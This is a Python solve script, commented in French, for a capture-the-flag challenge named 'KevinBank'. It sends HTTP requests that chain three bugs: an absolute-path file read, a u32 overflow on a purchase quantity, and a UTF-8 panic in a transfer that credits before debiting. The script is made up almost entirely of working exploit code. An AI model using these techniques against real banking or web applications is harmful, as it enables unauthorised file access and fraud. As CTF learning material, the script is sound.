#!/usr/bin/env python3
"""KevinBank : récupère les trois morceaux du flag.

Usage : python3 solve.py http://<instance>:8080
Bibliothèque standard uniquement.

1. /recu?fichier=/tmp/kevinbank/flag1.txt : join() avec un chemin absolu remplace la base.
2. 536870912 graines dorées : 7000 x 536870912 = 2^32 x 875, soit 0 en u32 (release).
3. Virement avec un mémo qui coupe un caractère UTF-8 au 140e octet : panic après le
   crédit du destinataire, avant le débit. On achète ensuite le coffre avec ce compte.
"""
import http.cookiejar
import re
import secrets
import sys
import urllib.error
import urllib.parse
import urllib.request

base = sys.argv[1].rstrip("/")


def client():
    return urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))


def post(c, path, **data):
    try:
        return c.open(base + path, urllib.parse.urlencode(data).encode()).read().decode()
    except (urllib.error.URLError, ConnectionError, http.client.HTTPException):
        return ""


def compte(c):
    pseudo = "j" + secrets.token_hex(6)
    post(c, "/inscription", pseudo=pseudo, mdp="x")
    return pseudo


def flag(html):
    return re.search(r"(?:graines dorées|s'ouvre) : ([^<]+)<", html).group(1)


a, b = client(), client()
compte(a)
pseudo_b = compte(b)

part1 = a.open(base + "/recu?fichier=/tmp/kevinbank/flag1.txt").read().decode().strip()
print("morceau 1 :", part1)

html = post(a, "/achat", article="dorees", quantite="536870912")
part2 = flag(html)
print("morceau 2 :", part2)

post(a, "/virement", destinataire=pseudo_b, montant="1000000000", memo="a" + "é" * 70)
html = post(b, "/achat", article="coffre", quantite="1")
part3 = re.search(r"s'ouvre : ([^<]+)<", html).group(1)
print("morceau 3 :", part3)

print(part1 + part2 + part3)
